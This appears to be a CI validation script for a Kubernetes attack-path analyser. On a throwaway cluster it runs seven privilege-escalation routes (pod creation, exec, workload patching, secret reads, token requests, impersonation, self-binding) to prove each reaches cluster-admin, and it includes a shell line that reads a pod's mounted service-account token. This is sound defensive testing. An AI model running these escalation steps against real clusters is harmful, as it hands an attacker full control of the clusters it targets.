/**
 * Runs each route the engine reports for real on the throwaway cluster, and checks the
 * attacker truly reaches cluster-admin — not just that the requests would be allowed.
 *
 * Each route starts from an app's own service-account token and ends by creating a
 * ClusterRoleBinding to cluster-admin. Kubernetes refuses that to anyone who isn't
 * already admin, so a binding named proof-<app> is proof the route worked end to end.
 *
 * Usage: node ci/prove/routes.ts <export folder>, on the cluster the runner created.
 * CI only; guard() refuses any cluster the runner did not create this run.
 */
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { readFiles } from '../../src/reader/index.ts';
import { findRoutes } from '../../src/routes/index.ts';
import { CONTEXT } from './guard.ts';
import { guard } from './cluster.ts';

const ATTACK_IMAGE = 'curlimages/curl:8.11.1';
const PRIZE = { namespace: 'vault', account: 'root' };

interface Kubectl {
  token?: string;
  as?: string;
  input?: string;
  check?: boolean;
}

function kube(args: string[], opts: Kubectl = {}): { status: number; stdout: string } {
  const base = ['--context', CONTEXT];
  if (opts.token) base.push('--token', opts.token);
  if (opts.as) base.push('--as', opts.as);
  const result = spawnSync('kubectl', [...base, ...args], { input: opts.input, encoding: 'utf8' });
  if (opts.check !== false && result.status !== 0) {
    throw new Error(`kubectl ${args.join(' ')} failed: ${result.stderr.trim()}`);
  }
  return { status: result.status ?? 1, stdout: result.stdout };
}

function sleepSync(ms: number): void {
  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, ms);
}

/** Mints the token an app's pod would already hold. Same identity, same permissions. */
function mintToken(namespace: string, account: string): string {
  return kube(['create', 'token', account, '-n', namespace, '--duration=1h']).stdout.trim();
}

/** The admin-only action that proves a credential can do anything. */
function clusterAdminBinding(
  name: string,
  subject = { kind: 'ServiceAccount', name: PRIZE.account, namespace: PRIZE.namespace },
): string {
  return JSON.stringify({
    apiVersion: 'rbac.authorization.k8s.io/v1',
    kind: 'ClusterRoleBinding',
    metadata: { name },
    roleRef: { apiGroup: 'rbac.authorization.k8s.io', kind: 'ClusterRole', name: 'cluster-admin' },
    subjects: [subject],
  });
}

/** A shell line that, run as the prize account, creates the proof binding from inside a pod. */
function attackFromPod(proof: string): string {
  const dir = '/var/run/secrets/kubernetes.io/serviceaccount';
  return (
    `T=$(cat ${dir}/token); ` +
    `curl -sS --fail-with-body --cacert ${dir}/ca.crt ` +
    `-H "Authorization: Bearer $T" -H 'Content-Type: application/json' ` +
    `-X POST https://kubernetes.default.svc/apis/rbac.authorization.k8s.io/v1/clusterrolebindings ` +
    `-d '${clusterAdminBinding(proof)}'`
  );
}

/** One proof for each rule. Each drives the route, leaving behind the binding proof-<app>. */
const PROOFS: Record<string, (app: string, token: string, proof: string) => void> = {
  // Create a pod next to the prize that runs as it, and have it use its token.
  'create-pods'(app, token, proof) {
    const pod = {
      apiVersion: 'v1',
      kind: 'Pod',
      metadata: { name: `attacker-${app}`, namespace: PRIZE.namespace },
      spec: {
        serviceAccountName: PRIZE.account,
        restartPolicy: 'Never',
        containers: [
          {
            name: 'x',
            image: ATTACK_IMAGE,
            command: ['sh', '-c', `${attackFromPod(proof)}; sleep 3600`],
            securityContext: { allowPrivilegeEscalation: false },
          },
        ],
      },
    };
    kube(['apply', '-f', '-'], { token, input: JSON.stringify(pod) });
  },

  // Run a command in the prize pod, which already runs as the prize account.
  exec(_app, token, proof) {
    kube(['exec', '-n', PRIZE.namespace, 'keeper-0', '--', 'sh', '-c', attackFromPod(proof)], {
      token,
    });
  },

  // Change the prize pod's command so it runs the attack when it restarts.
  'change-workloads'(_app, token, proof) {
    const patch = {
      spec: {
        template: {
          spec: {
            containers: [
              { name: 'app', command: ['sh', '-c', `${attackFromPod(proof)}; sleep 3600`] },
            ],
          },
        },
      },
    };
    kube(
      [
        'patch',
        'statefulset',
        'keeper',
        '-n',
        PRIZE.namespace,
        '--type',
        'strategic',
        '-p',
        JSON.stringify(patch),
      ],
      {
        token,
      },
    );
  },

  // Read the secret that holds the prize account's token, then use it.
  'read-secrets'(_app, token, proof) {
    const b64 = kube(
      ['get', 'secret', 'root-token', '-n', PRIZE.namespace, '-o', 'jsonpath={.data.token}'],
      { token },
    ).stdout.trim();
    assert(b64, 'the root-token secret has no token yet');
    const rootToken = Buffer.from(b64, 'base64').toString('utf8');
    kube(['create', '-f', '-'], { token: rootToken, input: clusterAdminBinding(proof) });
  },

  // Ask Kubernetes for a fresh token of the prize account, then use it.
  'request-tokens'(_app, token, proof) {
    const rootToken = kube(['create', 'token', PRIZE.account, '-n', PRIZE.namespace], {
      token,
    }).stdout.trim();
    kube(['create', '-f', '-'], { token: rootToken, input: clusterAdminBinding(proof) });
  },

  // Act as the prize account directly.
  impersonate(_app, token, proof) {
    kube(['create', '-f', '-'], {
      token,
      as: `system:serviceaccount:${PRIZE.namespace}:${PRIZE.account}`,
      input: clusterAdminBinding(proof),
    });
  },

  // Grant yourself cluster-admin. Creating this binding is both the attack and the
  // admin-only action, since Kubernetes blocks it for anyone without "bind" or admin.
  bind(app, token, proof) {
    const self = { kind: 'ServiceAccount', name: app, namespace: 'market' };
    kube(['create', '-f', '-'], { token, input: clusterAdminBinding(proof, self) });
  },
};

/** Waits for the proof binding to appear, meaning the route reached cluster-admin. */
function reachedAdmin(proof: string): boolean {
  for (let tries = 0; tries < 60; tries++) {
    if (kube(['get', 'clusterrolebinding', proof], { check: false }).status === 0) return true;
    sleepSync(2000);
  }
  return false;
}

const folder = process.argv[2];
if (!folder) throw new Error('usage: node ci/prove/routes.ts <export folder>');

guard(); // refuse any cluster but the throwaway one the runner created

const files = readdirSync(folder).map((name) => ({
  name,
  bytes: readFileSync(join(folder, name)),
}));
const { routes } = findRoutes(readFiles(files).cluster);
const toProve = routes
  .filter((route) => route.goal === 'cluster' && route.from.namespace === 'market')
  .sort((a, b) => a.from.name.localeCompare(b.from.name));

console.log(`Running ${toProve.length} routes for real:\n`);
const results: { app: string; rule: string; ok: boolean; error?: string }[] = [];
for (const route of toProve) {
  const app = route.from.name;
  const rule = route.steps[1]?.rule ?? '(none)';
  const proof = `proof-${app}`;
  try {
    const run = PROOFS[rule];
    if (!run) throw new Error(`no proof for rule "${rule}"`);
    run(app, mintToken('market', app), proof);
    const ok = reachedAdmin(proof);
    results.push({ app, rule, ok });
    console.log(`  ${ok ? 'proved ' : 'FAILED '} ${app} (${rule}) -> cluster-admin`);
  } catch (error) {
    const message = error instanceof Error ? error.message : String(error);
    results.push({ app, rule, ok: false, error: message });
    console.log(`  FAILED  ${app} (${rule}): ${message}`);
  }
}

const provenRules = new Set(results.filter((r) => r.ok).map((r) => r.rule));
const expectedRules = [
  'create-pods',
  'exec',
  'change-workloads',
  'read-secrets',
  'request-tokens',
  'impersonate',
  'bind',
];
console.log(`\nproved ${provenRules.size} of ${expectedRules.length} rules for real`);
assert.deepEqual([...provenRules].sort(), [...expectedRules].sort(), 'every rule proved');
assert(
  results.every((r) => r.ok),
  'every route reached cluster-admin',
);
